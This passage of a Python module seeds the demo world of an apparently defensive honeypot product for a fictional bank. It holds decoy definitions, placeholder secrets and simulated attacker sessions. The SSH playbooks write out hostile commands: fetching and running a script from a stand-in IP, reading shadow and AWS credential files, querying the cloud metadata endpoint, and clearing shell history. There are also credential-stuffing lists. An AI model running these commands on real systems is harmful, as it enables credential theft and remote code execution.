# SPDX-License-Identifier: Apache-2.0
# Copyright 2026 Victor Guedes De Lima and the Decoy contributors
"""Tessiva Bank demo world: people, decoy catalog, attack-session builders.

Pure data and generators (no I/O). Everything is fictional, see docs/demo-world.md.
Attacker IPs are RFC 5737 only; internal IPs are RFC 1918.
"""

import dataclasses
import random
from dataclasses import dataclass, field
from typing import Any

from decoy.db.enums import DecoyType, EventAction, MemberRole, Protocol
from decoy.engine.fixtures import (
    FIREFOX_UA,
    SCANNER_UA,
    SeedEvent,
    ai_agent_scenario,
    human_operator_scenario,
)

PASSWORD = "decoy-demo-123"
ORG = "Tessiva Bank"
WS_PROD, WS_CORP, WS_STG = "Production", "Corporate IT", "Staging"
PRIMARY_EMAIL = "marina.albuquerque@tessivabank.com.br"

PEOPLE: list[tuple[str, str, MemberRole]] = [
    ("Marina Albuquerque", PRIMARY_EMAIL, MemberRole.OWNER),
    ("Rafael Nogueira", "rafael.nogueira@tessivabank.com.br", MemberRole.ADMIN),
    ("Juliana Prado", "juliana.prado@tessivabank.com.br", MemberRole.ANALYST),
    ("Thiago Menezes", "thiago.menezes@tessivabank.com.br", MemberRole.ANALYST),
    ("Camila Rezende", "camila.rezende@tessivabank.com.br", MemberRole.ANALYST),
    ("Bruno Tavares", "bruno.tavares@tessivabank.com.br", MemberRole.VIEWER),
]
TRIAGERS = [PEOPLE[2][1], PEOPLE[3][1], PEOPLE[0][1], PEOPLE[1][1], PEOPLE[4][1]]
TRIAGE_WEIGHTS = [34, 26, 18, 14, 8]


@dataclass(frozen=True, slots=True)
class DecoySpec:
    key: str
    type: DecoyType
    name: str
    placement: str
    tags: tuple[str, ...] = ()
    config: dict[str, Any] = field(default_factory=dict)
    status: str = "active"


T = DecoyType

# Config overrides for the 12 core decoys defined in decoy.engine.fixtures.DEMO_DECOYS.
CORE_CONFIG: dict[str, dict[str, Any]] = {
    "admin_app": {
        "hostname": "admin.tessivabank.com.br",
        "app_title": "Tessiva Back-office",
    },
    "billing_api": {
        "hostname": "api.tessivabank.com.br",
        "api_title": "Billing API v1",
        "record_count": 120,
    },
    "runbook_doc": {"format": "readme", "title": "PIX settlement runbook"},
    "aws_deploy": {
        "iam_username": "ci-deploy",
        "region": "sa-east-1",
        "profile_name": "tessiva-prod",
        "account_id": "482913057716",
    },
    "mcp_tools": {"server_name": "tessiva-internal-tools"},
    "ssh_bastion": {
        "hostname": "bastion-02.tessiva.internal",
        "username": "deploy",
        "banner": "SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.5",
    },
    "api_token": {"token_prefix": "sk_live_", "service_label": "Billing service"},
    "db_payments": {"database": "pixcore", "username": "pix_app_rw"},
    "kube_payments": {"namespace": "pix-core", "secret_name": "pix-core-sa-token"},
    "canary_backup": {},
    "env_file": {"format": "env", "title": ".env (customer-portal)"},
    "canary_wiki": {},
}

PROD_EXTRAS: list[DecoySpec] = [
    DecoySpec(
        "partner_portal",
        T.HTTP_APP,
        "Partner portal login",
        "prod/web/partners",
        ("web", "external"),
        {"hostname": "portal-parceiros.tessivabank.com.br", "app_title": "Portal de Parceiros"},
    ),
    DecoySpec(
        "jenkins_ci",
        T.HTTP_APP,
        "Jenkins (legacy build server)",
        "prod/ci/jenkins",
        ("ci",),
        {"hostname": "jenkins.tessiva.internal", "template": "jenkins", "app_title": "Jenkins"},
    ),
    DecoySpec(
        "grafana_ops",
        T.HTTP_APP,
        "Grafana ops dashboards",
        "prod/observability/grafana",
        ("observability",),
        {
            "hostname": "status.tessivabank.com.br",
            "template": "grafana",
            "app_title": "Tessiva Ops",
        },
    ),
    DecoySpec(
        "auth_console",
        T.HTTP_APP,
        "Auth gateway admin console",
        "prod/identity/auth-gateway",
        ("identity",),
        {"hostname": "auth-gateway.tessiva.internal", "app_title": "Auth Gateway Console"},
    ),
    DecoySpec(
        "customer_api",
        T.REST_API,
        "Customer records API v2",
        "prod/api/customers",
        ("api", "pii"),
        {
            "hostname": "api.tessivabank.com.br",
            "api_title": "Customer Records API",
            "record_count": 400,
        },
    ),
    DecoySpec(
        "billing_internal",
        T.REST_API,
        "Billing internal API",
        "prod/api/billing-internal",
        ("api",),
        {
            "hostname": "billing.tessiva.internal",
            "api_title": "Billing Internal",
            "enable_graphql": False,
        },
    ),
    DecoySpec(
        "canary_ledger",
        T.URL_CANARY,
        "PIX ledger archive export link",
        "prod/storage/ledger",
        ("canary", "storage"),
        {"response": "redirect", "redirect_url": "https://docs.tessivabank.com.br/maintenance"},
    ),
    DecoySpec(
        "canary_artifacts",
        T.URL_CANARY,
        "CI artifacts bucket link",
        "prod/storage/ci-artifacts",
        ("canary",),
    ),
    DecoySpec(
        "canary_board",
        T.URL_CANARY,
        "Q3 board deck share link",
        "corp/shared-drive",
        ("canary", "finance"),
        {"response": "gif"},
    ),
    DecoySpec(
        "canary_vault_unseal",
        T.URL_CANARY,
        "Vault unseal keys share link",
        "prod/secrets/vault",
        ("canary", "secrets"),
    ),
    DecoySpec(
        "token_datadog",
        T.API_TOKEN,
        "Datadog API key (obs-prod)",
        "prod/observability/datadog",
        ("api", "saas"),
        {"token_prefix": "dd_", "service_label": "Datadog"},
    ),
    DecoySpec(
        "token_github",
        T.API_TOKEN,
        "GitHub PAT (svc-release)",
        "prod/ci/github",
        ("ci", "supply-chain"),
        {"token_prefix": "ghp_", "service_label": "GitHub"},
    ),
    DecoySpec(
        "token_okta",
        T.API_TOKEN,
        "Okta SSWS token (provisioning)",
        "prod/identity/okta",
        ("identity",),
        {"token_prefix": "00", "service_label": "Okta"},
    ),
    DecoySpec(
        "token_dict",
        T.API_TOKEN,
        "PIX DICT gateway key",
        "prod/api/pix-dict",
        ("api", "pix"),
        {"token_prefix": "pk_live_", "service_label": "PIX DICT"},
    ),
    DecoySpec(
        "aws_terraform",
        T.AWS_CREDENTIALS,
        "terraform-state AWS keys",
        "prod/iac/terraform",
        ("cloud", "iac"),
        {
            "iam_username": "svc-terraform-state",
            "region": "sa-east-1",
            "account_id": "482913057716",
        },
    ),
    DecoySpec(
        "aws_backup",
        T.AWS_CREDENTIALS,
        "backup-operator AWS keys",
        "prod/storage/backups",
        ("cloud",),
        {
            "iam_username": "backup-operator",
            "region": "us-east-1",
            "profile_name": "backup",
            "account_id": "482913057716",
        },
    ),
    DecoySpec(
        "db_readonly",
        T.DB_CREDENTIALS,
        "pix-core-db read-only replica",
        "prod/db/pix-core",
        ("db",),
        {"database": "pixcore", "username": "pix_ro"},
    ),
    DecoySpec(
        "db_reporting",
        T.DB_CREDENTIALS,
        "db-primary reporting user",
        "prod/db/primary",
        ("db",),
        {"database": "reporting", "username": "rpt_svc"},
    ),
    DecoySpec(
        "db_billing",
        T.DB_CREDENTIALS,
        "billing-db migration user",
        "prod/db/billing",
        ("db",),
        {"database": "billing", "username": "flyway_migrate"},
    ),
    DecoySpec(
        "kube_gateway",
        T.KUBE_SECRET,
        "payments-gateway credentials",
        "prod/k8s/payments",
        ("k8s",),
        {"namespace": "payments", "secret_name": "gateway-credentials"},
    ),
    DecoySpec(
        "kube_portal",
        T.KUBE_SECRET,
        "customer-portal api token",
        "prod/k8s/customer-portal",
        ("k8s",),
        {"namespace": "customer-portal", "secret_name": "api-token"},
    ),
    DecoySpec(
        "doc_aws_notes",
        T.DOCUMENT,
        "AWS bootstrap notes",
        "corp/wiki/cloud",
        ("docs", "cloud"),
        {"title": "AWS account bootstrap notes"},
    ),
    DecoySpec(
        "doc_tf_readme",
        T.DOCUMENT,
        "Terraform backend README",
        "prod/iac/terraform",
        ("docs", "iac"),
        {"format": "readme", "title": "Terraform backend (state bucket access)"},
    ),
    DecoySpec(
        "doc_env_prod",
        T.DOCUMENT,
        ".env.production backup",
        "prod/web/customer-portal",
        ("docs",),
        {"format": "env", "title": ".env.production.bak"},
    ),
    DecoySpec(
        "doc_vault_recovery",
        T.DOCUMENT,
        "Vault recovery procedure",
        "prod/secrets/vault",
        ("docs", "secrets"),
        {"title": "Vault recovery procedure"},
        "draft",
    ),
    DecoySpec(
        "ssh_dbprimary",
        T.SSH_SERVICE,
        "db-primary SSH",
        "prod/network/db-primary",
        ("ssh",),
        {"hostname": "db-primary.tessiva.internal", "username": "postgres"},
    ),
    DecoySpec(
        "ssh_jenkins",
        T.SSH_SERVICE,
        "jenkins SSH",
        "prod/ci/jenkins",
        ("ssh",),
        {"hostname": "jenkins.tessiva.internal", "username": "jenkins"},
        "disabled",
    ),
    DecoySpec(
        "mcp_finance",
        T.MCP_SERVER,
        "Finance analytics MCP",
        "prod/ai/finance",
        ("ai",),
        {
            "server_name": "finance-analytics",
            "bait_tools": ["query_customer_db", "run_diagnostics"],
        },
    ),
]

CORP_KEYS = [
    "admin_app",
    "runbook_doc",
    "ssh_bastion",
    "api_token",
    "db_payments",
    "kube_payments",
    "canary_wiki",
    "env_file",
]
STG_KEYS = [
    "admin_app",
    "billing_api",
    "runbook_doc",
    "aws_deploy",
    "mcp_tools",
    "api_token",
    "env_file",
    "canary_backup",
]

CORP_OVERRIDES: dict[str, dict[str, Any]] = {
    "admin_app": {
        "name": "Intranet admin portal",
        "placement": "corp/web/intranet",
        "config": {"hostname": "wiki.tessiva.internal", "app_title": "Tessiva Intranet Admin"},
    },
    "runbook_doc": {"name": "VPN troubleshooting runbook", "placement": "corp/wiki/it"},
    "ssh_bastion": {
        "name": "dc01 jump host SSH",
        "placement": "corp/network/dc01",
        "config": {"hostname": "dc01.corp.tessiva.internal", "username": "svc_backup"},
    },
    "api_token": {
        "name": "M365 Graph service token",
        "placement": "corp/m365",
        "config": {"token_prefix": "eyJ0", "service_label": "Microsoft Graph"},
    },
    "db_payments": {
        "name": "HR system DB credentials",
        "placement": "corp/hr/db",
        "config": {"database": "hrsys", "username": "hr_app"},
    },
    "kube_payments": {
        "name": "endpoint-mgmt secret",
        "placement": "corp/k8s/endpoints",
        "config": {"namespace": "endpoint-mgmt", "secret_name": "intune-bridge"},
    },
    "canary_wiki": {"name": "Wiki on-call escalation link", "placement": "corp/wiki"},
    "env_file": {
        "name": "Legacy .env (intranet)",
        "placement": "corp/web/intranet",
        "config": {"format": "env", "title": ".env (intranet)"},
    },
}
STG_OVERRIDES: dict[str, dict[str, Any]] = {
    "admin_app": {
        "name": "Staging admin console",
        "placement": "staging/web/admin",
        "config": {
            "hostname": "admin.tessivabank.com.br",
            "app_title": "Tessiva Back-office (staging)",
        },
    },
    "billing_api": {"name": "Billing API (staging)", "placement": "staging/api/billing"},
    "runbook_doc": {"name": "Deploy pipeline runbook", "placement": "staging/ci/deploy"},
    "aws_deploy": {
        "name": "staging deploy AWS keys",
        "placement": "staging/ci/deploy",
        "config": {
            "iam_username": "stg-deploy",
            "region": "us-east-1",
            "profile_name": "tessiva-stg",
            "account_id": "733105298440",
        },
    },
    "mcp_tools": {
        "name": "Dev tools MCP server",
        "placement": "staging/ai/tools",
        "config": {"server_name": "tessiva-dev-tools"},
    },
    "api_token": {"name": "Staging billing token", "placement": "staging/api/billing"},
    "env_file": {
        "name": "Legacy .env (staging portal)",
        "placement": "staging/web/admin",
        "config": {"format": "env", "title": ".env (staging)"},
    },
    "canary_backup": {"name": "Staging DB dump link", "placement": "staging/storage/dumps"},
}

# --- Sensors ----------------------------------------------------------------------------------

# (name, kind, version, state, last_seen_ago_min, queue, dropped)
PROD_SENSORS = [
    ("edge-gru-01", "trap", "0.4.2", "online", 0.2, 0, 0),
    ("edge-gru-02", "ssh", "0.4.2", "online", 0.4, 0, 0),
    ("edge-iad-01", "trap", "0.4.2", "online", 0.3, 2, 0),
    ("edge-fra-01", "trap", "0.4.1", "online", 1.1, 5, 0),
    ("edge-sin-01", "ssh", "0.4.0", "degraded", 1.6, 1480, 312),
    ("edge-syd-01", "trap", "0.4.1", "offline", 2300.0, 0, 0),
    ("edge-jnb-01", "trap", "0.4.2", "pending", None, 0, 0),
]
CORP_SENSORS = [
    ("edge-gru-03", "trap", "0.4.2", "online", 0.5, 0, 0),
    ("edge-gru-04", "ssh", "0.4.2", "online", 0.6, 1, 0),
]
STG_SENSORS = [
    ("edge-iad-02", "trap", "0.4.2", "online", 0.7, 0, 0),
    ("edge-iad-03", "ssh", "0.4.1", "online", 6.0, 38, 0),
]

INTEGRATIONS: dict[str, list[dict[str, Any]]] = {
    WS_PROD: [
        {
            "name": "splunk-hec-prod",
            "enabled": True,
            "min_severity": "medium",
            "status": "success",
            "config": {
                "type": "splunk_hec",
                "url": "https://splunk-hec.tessiva.internal:8088",
                "token": "7c1e4a52-90d3-4b8e-a1f6-3d5b2e8c7f10",
                "index": "sec_deception",
                "source": "decoy",
                "sourcetype": "decoy:alert",
                "verify_tls": True,
            },
        },
        {
            "name": "soar-playbooks",
            "enabled": True,
            "min_severity": "high",
            "status": "success",
            "config": {
                "type": "webhook",
                "url": "https://soar.tessiva.internal/api/hooks/decoy-alerts",
                "secret": "whsec_9f3b7a10c4d84e2a8b5c",
                "headers": {"X-Tenant": "tessiva-prod"},
            },
        },
        {
            "name": "#sec-deception-alerts",
            "enabled": True,
            "min_severity": "high",
            "status": "success",
            "config": {
                "type": "slack",
                "webhook_url": "https://slack-relay.tessiva.internal/services/T04TESSIVA/B07DECOY01/Xk29fQp8LmN3vR7sTa1ZwYb4",
            },
        },
        {
            "name": "syslog-01 (SIEM relay)",
            "enabled": True,
            "min_severity": "low",
            "status": "success",
            "config": {
                "type": "syslog",
                "host": "syslog-01.tessiva.internal",
                "port": 6514,
                "transport": "tcp",
                "app_name": "decoy",
                "facility": 16,
            },
        },
        {
            "name": "pagerduty-bridge",
            "enabled": True,
            "min_severity": "critical",
            "status": "failure",
            "error": "POST https://pager-bridge.tessiva.internal/v1/enqueue failed: 503 Service Unavailable after 3 attempts",
            "config": {
                "type": "webhook",
                "url": "https://pager-bridge.tessiva.internal/v1/enqueue",
                "secret": "whsec_41d8e07b6a2c95f3e1d0",
                "headers": {},
            },
        },
        {
            "name": "splunk-hec-dr (standby)",
            "enabled": False,
            "min_severity": "medium",
            "status": None,
            "config": {
                "type": "splunk_hec",
                "url": "https://splunk-dr.tessiva.internal:8088",
                "token": "b8d20f6e-1c47-4a93-8e5d-72a9c3f01b64",
                "index": "sec_deception",
                "source": "decoy",
                "sourcetype": "decoy:alert",
                "verify_tls": True,
            },
        },
    ],
    WS_CORP: [
        {
            "name": "splunk-hec-corp",
            "enabled": True,
            "min_severity": "medium",
            "status": "success",
            "config": {
                "type": "splunk_hec",
                "url": "https://splunk-hec.tessiva.internal:8088",
                "token": "0e5a91c3-7d2f-4b68-9a14-c8f3e6b2d075",
                "index": "sec_corp_deception",
                "source": "decoy",
                "sourcetype": "decoy:alert",
                "verify_tls": True,
            },
        },
        {
            "name": "#it-sec-triage",
            "enabled": True,
            "min_severity": "high",
            "status": "success",
            "config": {
                "type": "slack",
                "webhook_url": "https://slack-relay.tessiva.internal/services/T04TESSIVA/B07DECOY02/Qm81xTn5VcR2wLd9JbYe6HaF",
            },
        },
    ],
    WS_STG: [
        {
            "name": "soar-playbooks (staging)",
            "enabled": True,
            "min_severity": "medium",
            "status": "success",
            "config": {
                "type": "webhook",
                "url": "https://soar.tessiva.internal/api/hooks/decoy-alerts-stg",
                "secret": "whsec_77ab03e9d1c64f28b5a0",
                "headers": {"X-Tenant": "tessiva-stg"},
            },
        },
        {
            "name": "syslog-01 (staging)",
            "enabled": True,
            "min_severity": "low",
            "status": "success",
            "config": {
                "type": "syslog",
                "host": "syslog-01.tessiva.internal",
                "port": 514,
                "transport": "udp",
                "app_name": "decoy-stg",
                "facility": 17,
            },
        },
    ],
}

# (name, ago_days, last_used_ago_h or None, revoked)
API_KEYS: dict[str, list[tuple[str, int, float | None, bool]]] = {
    WS_PROD: [
        ("splunk-forwarder", 118, 0.1, False),
        ("soar-playbooks", 96, 0.3, False),
        ("soc-copilot-mcp", 41, 1.5, False),
        ("grafana-datasource", 73, 5.0, False),
        ("terraform-decoy-provisioner", 64, 52.0, False),
        ("ci-pipeline-rotation", 150, 700.0, True),
    ],
    WS_CORP: [("splunk-forwarder", 84, 0.2, False), ("soar-playbooks", 52, 2.0, False)],
    WS_STG: [("ci-github-actions", 60, 3.0, False), ("lab-runner", 33, 20.0, False)],
}

# --- Attack session builders --------------------------------------------------------------------

NET_A, NET_B, NET_C = "192.0.2", "198.51.100", "203.0.113"


def pool(rng: random.Random, n: int) -> list[str]:
    nets = [NET_A, NET_B, NET_C]
    out: list[str] = []
    while len(out) < n:
        ip = f"{rng.choice(nets)}.{rng.randint(2, 253)}"
        if ip not in out:
            out.append(ip)
    return out


def _scale(events: list[SeedEvent], rng: random.Random, lo: float, hi: float) -> list[SeedEvent]:
    f = rng.uniform(lo, hi)
    return [dataclasses.replace(e, offset_s=round(e.offset_s * f, 3)) for e in events]


def ai_agent(ip: str, rng: random.Random) -> list[SeedEvent]:
    client, version = rng.choice(
        [
            ("claude-code", "2.1.0"),
            ("claude-code", "2.0.43"),
            ("langgraph-agent", "0.4.2"),
            ("openai-agents", "1.3.0"),
            ("cursor", "1.2.4"),
            ("autogen-core", "0.6.1"),
        ]
    )
    ua = rng.choice(
        [
            "python-httpx/0.28.1",
            "python-requests/2.32.3",
            "python-httpx/0.27.2",
            "Anthropic/Python 0.52.1",
        ]
    )
    events = ai_agent_scenario().events
    keep = len(events) - rng.choice([0, 0, 3, 6])
    out: list[SeedEvent] = []
    for e in events[:keep]:
        kw: dict[str, Any] = {"src_ip": ip, "src_port": rng.randint(32768, 60999)}
        if e.mcp:
            kw["mcp"] = {**e.mcp, "client_name": client, "client_version": version}
            kw["user_agent"] = f"{client}/{version}"
        elif e.protocol == Protocol.HTTP:
            kw["user_agent"] = ua
        out.append(dataclasses.replace(e, **kw))
    return _scale(out, rng, 0.6, 1.8)


def human_web(ip: str, rng: random.Random) -> list[SeedEvent]:
    ua = rng.choice(
        [
            FIREFOX_UA,
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Safari/605.1.15",
        ]
    )
    out = [
        dataclasses.replace(e, src_ip=ip, user_agent=ua, src_port=rng.randint(32768, 60999))
        for e in human_operator_scenario().events
    ]
    return _scale(out, rng, 0.7, 1.6)


_SSH_PLAYBOOKS: list[list[str]] = [
    [
        "id",
        "uname -a",
        "cat /etc/passwd",
        "ls -la /home",
        "sl",
        "cd /tmp",
        "wget http://203.0.113.9/x/k.sh -O k.sh",
        "chmod +x k.sh",
        "./k.sh",
        "cat ~/.aws/credentials",
        "history -c",
        "exit",
    ],
    [
        "whoami",
        "hostname",
        "env | grep -i aws",
        "cat ~/.aws/credentials",
        "cta /etc/shadow",
        "cat /etc/shadow",
        "find / -name '*.pem' 2>/dev/null",
        "ls /var/backups",
        "curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        "exit",
    ],
    [
        "kubectl get pods -A",
        "kubectl get secrets -n pix-core",
        "cat /var/run/secrets/kubernetes.io/serviceaccount/token",
        "ls -la /srv/pix",
        "cd /srv/pix",
        "cat .env",
        "psql -h pix-core-db.tessiva.internal -U pix_app_rw pixcore",
        "exit",
    ],
    [
        "w",
        "last -n 5",
        "ps aux | grep -v grep | grep -i java",
        "cat /etc/hosts",
        "ls /opt",
        "ls -la ~/.ssh",
        "cat ~/.ssh/known_hosts",
        "ssh deploy@10.20.4.17",
        "exit",
    ],
]


def human_ssh(ip: str, rng: random.Random, ssh_key: str = "ssh_bastion") -> list[SeedEvent]:
    cv = rng.choice(
        [
            "SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13",
            "SSH-2.0-OpenSSH_9.7",
            "SSH-2.0-PuTTY_Release_0.81",
        ]
    )
    base = dict(
        protocol=Protocol.SSH,
        src_ip=ip,
        decoy_key=ssh_key,
        src_port=rng.randint(32768, 60999),
        latency_ms=30,
    )
    t = 0.0
    events = [
        SeedEvent(
            offset_s=0, action=EventAction.SSH_CONNECT, ssh={"client_version": cv}, status=0, **base
        )
    ]
    for u, pw in rng.sample(
        [("root", "toor"), ("admin", "admin123"), ("ubuntu", "ubuntu"), ("deploy", "deploy")], 2
    ):
        t += rng.uniform(3, 12)
        events.append(
            SeedEvent(
                offset_s=round(t, 2),
                action=EventAction.SSH_AUTH,
                ssh={"username": u, "password": pw, "client_version": cv},
                status=1,
                credential_literal=f"{u}:{pw}",
                **base,
            )
        )
    t += rng.uniform(6, 25)
    events.append(
        SeedEvent(
            offset_s=round(t, 2),
            action=EventAction.SSH_AUTH,
            ssh={"username": None, "client_version": cv},
            status=0,
            credential_key=ssh_key,
            **base,
        )
    )
    for cmd in rng.choice(_SSH_PLAYBOOKS):
        t += rng.choice([rng.uniform(1.5, 6), rng.uniform(4, 18), rng.uniform(20, 70)])
        events.append(
            SeedEvent(
                offset_s=round(t, 2),
                action=EventAction.SSH_COMMAND,
                ssh={"username": None, "command": cmd, "client_version": cv},
                status=0,
                **base,
            )
        )
    return events


_STUFF_USERS = [
    "ana.souza",
    "carlos.lima",
    "patricia.alves",
    "joao.ferreira",
    "fernanda.costa",
    "ricardo.martins",
    "luciana.gomes",
    "marcos.ribeiro",
    "beatriz.rocha",
    "paulo.araujo",
    "admin",
    "financeiro",
    "suporte",
    "tesouraria",
]
_STUFF_PW = [
    "Senha@2024",
    "Tessiva123",
    "Mudar@123",
    "Brasil2025!",
    "Qwerty123",
    "123456",
    "Password1",
    "Outubro#24",
    "Tessiva@2025",
    "Corinthians1910",
]


def credential_stuffer(
    ip: str, rng: random.Random, api_key: str | None = "billing_api"
) -> list[SeedEvent]:
    ua = rng.choice(
        [
            "python-requests/2.31.0",
            "python-requests/2.32.3",
            "Go-http-client/1.1",
            "Go-http-client/2.0",
        ]
    )
    n = rng.randint(55, 140)
    out: list[SeedEvent] = []
    t = 0.0
    use_api = api_key is not None and rng.random() < 0.4
    for i in range(n):
        user = f"{rng.choice(_STUFF_USERS)}@tessivabank.com.br"
        pw = rng.choice(_STUFF_PW)
        status = 429 if i % 47 == 46 else 401
        out.append(
            SeedEvent(
                offset_s=round(t, 3),
                protocol=Protocol.HTTP,
                action=EventAction.HTTP_REQUEST,
                src_ip=ip,
                src_port=rng.randint(32768, 60999),
                decoy_key=api_key if use_api else "admin_app",
                user_agent=ua,
                http={
                    "method": "POST",
                    "host": "api.tessivabank.com.br" if use_api else "admin.tessivabank.com.br",
                    "path": "/api/v1/auth/token" if use_api else "/login",
                    "query": "",
                    "headers": {"Content-Type": "application/x-www-form-urlencoded"},
                    "body_preview": f"username={user}&password={pw}",
                },
                status=status,
                latency_ms=rng.randint(90, 260),
                credential_literal=f"{user}:{pw}",
            )
        )
        t += rng.uniform(0.7, 2.6)
    if rng.random() < 0.45:
        out.append(
            SeedEvent(
                offset_s=round(t, 3),
                protocol=Protocol.HTTP,
                action=EventAction.HTTP_REQUEST,
                src_ip=ip,
                decoy_key="admin_app",
                user_agent=ua,
                http={
                    "method": "POST",
                    "host": "admin.tessivabank.com.br",
                    "path": "/login",
                    "query": "",
                    "headers": {},
                },
                status=302,
                latency_ms=140,
                credential_key="admin_app",
            )
        )
        t += 2.0
        out.append(
            SeedEvent(
                offset_s=round(t, 3),
                protocol=Protocol.HTTP,
                action=EventAction.HTTP_REQUEST,
                src_ip=ip,
                decoy_key="admin_app",
                user_agent=ua,
                http={
                    "method": "GET",
                    "host": "admin.tessivabank.com.br",
                    "path": "/users",
                    "query": "",
                    "headers": {},
                },
                status=200,
                latency_ms=110,
            )
        )
    return out


_SCAN_PATHS = [
    "/",
    "/.env",
    "/.git/config",
    "/wp-login.php",
    "/phpmyadmin/",
    "/server-status",
    "/actuator/env",
    "/actuator/health",
    "/api/v1/",
    "/swagger.json",
    "/openapi.json",
    "/graphql",
    "/admin",
    "/login",
    "/console",
    "/debug",
    "/backup.zip",
    "/config.json",
    "/.aws/credentials",
    "/id_rsa",
    "/db.sql",
    "/robots.txt",
    "/sitemap.xml",
    "/jenkins/",
    "/metrics",
    "/health",
    "/status",
    "/info",
    "/env",
    "/cgi-bin/",
    "/.DS_Store",
    "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
    "/hudson",
    "/solr/admin/info/system",
    "/owa/auth/logon.aspx",
    "/remote/login",
    "/.well-known/security.txt",
]
_SCAN_KINDS: dict[str, tuple[str, tuple[float, float]]] = {
    "nuclei": (SCANNER_UA, (0.15, 0.3)),
    "masscan": ("masscan/1.3 (https://github.com/robertdavidgraham/masscan)", (0.03, 0.08)),
    "zgrab": ("Mozilla/5.0 zgrab/0.x", (0.1, 0.25)),
    "gohttp": ("Go-http-client/1.1", (0.2, 0.5)),
    "curl": ("curl/7.88.1", (0.4, 1.2)),
}


def mass_scanner(
    ip: str,
    rng: random.Random,
    targets: list[tuple[str, str]],
    env_key: str | None,
    backup_key: str | None,
) -> list[SeedEvent]:
    """`targets` is a list of `(decoy_key, host)` pairs the sweep rotates over."""
    kind = rng.choice(list(_SCAN_KINDS))
    ua, (lo, hi) = _SCAN_KINDS[kind]
    n = rng.randint(25, 38) if kind == "masscan" else rng.randint(45, 150)
    paths = (
        [_SCAN_PATHS[i % len(_SCAN_PATHS)] for i in range(n)] if kind != "masscan" else ["/"] * n
    )
    out: list[SeedEvent] = []
    t = 0.0
    for i, path in enumerate(paths):
        key, host = targets[i % len(targets)]
        if path == "/.env" and env_key:
            key = env_key
        status = (
            200
            if path in {"/", "/login", "/health", "/robots.txt"}
            else (503 if i % 41 == 7 else 404)
        )
        out.append(
            SeedEvent(
                offset_s=round(t, 3),
                protocol=Protocol.HTTP,
                action=EventAction.HTTP_REQUEST,
                src_ip=ip,
                src_port=40000 + i,
                decoy_key=key,
                user_agent=ua,
                http={"method": "GET", "host": host, "path": path, "query": ""},
                status=status,
                latency_ms=rng.randint(30, 480),
            )
        )
        t += rng.uniform(lo, hi)
    if backup_key and rng.random() < 0.5:
        out.append(
            SeedEvent(
                offset_s=round(t, 3),
                protocol=Protocol.HTTP,
                action=EventAction.HTTP_REQUEST,
                src_ip=ip,
                decoy_key=backup_key,
                user_agent=ua,
                http={
                    "method": "GET",
                    "host": "api.tessivabank.com.br",
                    "path": "/c/backup",
                    "query": "",
                },
                status=200,
                latency_ms=60,
            )
        )
    return out


def insider(
    ip: str, rng: random.Random, wiki_key: str, doc_key: str, kube_key: str
) -> list[SeedEvent]:
    """Corp VPN address (RFC 1918) reading the wiki runbook, then using a kube service-account token."""
    t = 0.0
    out: list[SeedEvent] = []

    def add(
        dt: float, key: str, ua: str, host: str, path: str, status: int = 200, cred: bool = False
    ) -> None:
        nonlocal t
        t += dt
        out.append(
            SeedEvent(
                offset_s=round(t, 2),
                protocol=Protocol.HTTP,
                action=EventAction.HTTP_REQUEST,
                src_ip=ip,
                decoy_key=key,
                user_agent=ua,
                http={
                    "method": "GET",
                    "host": host,
                    "path": path,
                    "query": "",
                    "headers": {"Authorization": "Bearer <token>"} if cred else {},
                },
                status=status,
                latency_ms=70,
                credential_key=key if cred else None,
            )
        )

    add(0, wiki_key, "curl/8.5.0", "wiki.tessiva.internal", "/display/SRE/on-call-escalation")
    add(
        rng.uniform(20, 60),
        doc_key,
        "curl/8.5.0",
        "docs.tessivabank.com.br",
        "/runbooks/pix-settlement.md",
    )
    add(
        rng.uniform(40, 120),
        doc_key,
        "curl/8.5.0",
        "docs.tessivabank.com.br",
        "/runbooks/pix-settlement/rollback.md",
    )
    kua = "kubectl/v1.30.2 (linux/amd64) kubernetes/3e1e5d8"
    add(
        rng.uniform(60, 200),
        kube_key,
        kua,
        "api.tessivabank.com.br",
        "/api/v1/namespaces/pix-core/secrets",
        cred=True,
    )
    add(
        rng.uniform(5, 20),
        kube_key,
        kua,
        "api.tessivabank.com.br",
        "/api/v1/namespaces/pix-core/secrets/pix-core-sa-token",
        cred=True,
    )
    add(
        rng.uniform(5, 30),
        kube_key,
        kua,
        "api.tessivabank.com.br",
        "/apis/apps/v1/namespaces/pix-core/deployments",
        403,
        cred=True,
    )
    return out


def supply_chain(
    ip: str, rng: random.Random, token_key: str, aws_key: str, db_key: str | None
) -> list[SeedEvent]:
    """Leaked GitHub token canary replayed from a CI runner, pivoting to cloud and DB."""
    ua = "actions-runner/2.320.1 (linux; x64)"
    host = "api.tessivabank.com.br"
    out: list[SeedEvent] = []
    t = 0.0
    for path, status in [
        ("/v3/user", 200),
        ("/v3/user/orgs", 200),
        ("/v3/orgs/tessiva/repos", 200),
        ("/v3/repos/tessiva/pix-core/actions/secrets", 403),
        ("/v3/repos/tessiva/pix-core/contents/.github/workflows/deploy.yml", 200),
        ("/v3/repos/tessiva/infra/contents/terraform/prod.tfvars", 404),
    ]:
        t += rng.uniform(0.6, 2.2)
        out.append(
            SeedEvent(
                offset_s=round(t, 2),
                protocol=Protocol.HTTP,
                action=EventAction.HTTP_REQUEST,
                src_ip=ip,
                decoy_key=token_key,
                user_agent=ua,
                http={
                    "method": "GET",
                    "host": host,
                    "path": path,
                    "query": "",
                    "headers": {"Authorization": "Bearer <token>"},
                },
                status=status,
                latency_ms=90,
                credential_key=token_key,
            )
        )
    for svc, op, st in [
        ("sts", "GetCallerIdentity", 200),
        ("s3", "ListBuckets", 200),
        ("s3", "ListObjectsV2", 200),
        ("secretsmanager", "ListSecrets", 403),
    ]:
        t += rng.uniform(1.0, 3.5)
        out.append(
            SeedEvent(
                offset_s=round(t, 2),
                protocol=Protocol.AWS,
                action=EventAction.AWS_API_CALL,
                src_ip=ip,
                decoy_key=aws_key,
                user_agent="aws-cli/2.17.40 Python/3.11.9 Linux/6.5.0-1025-azure exe/x86_64.ubuntu.22",
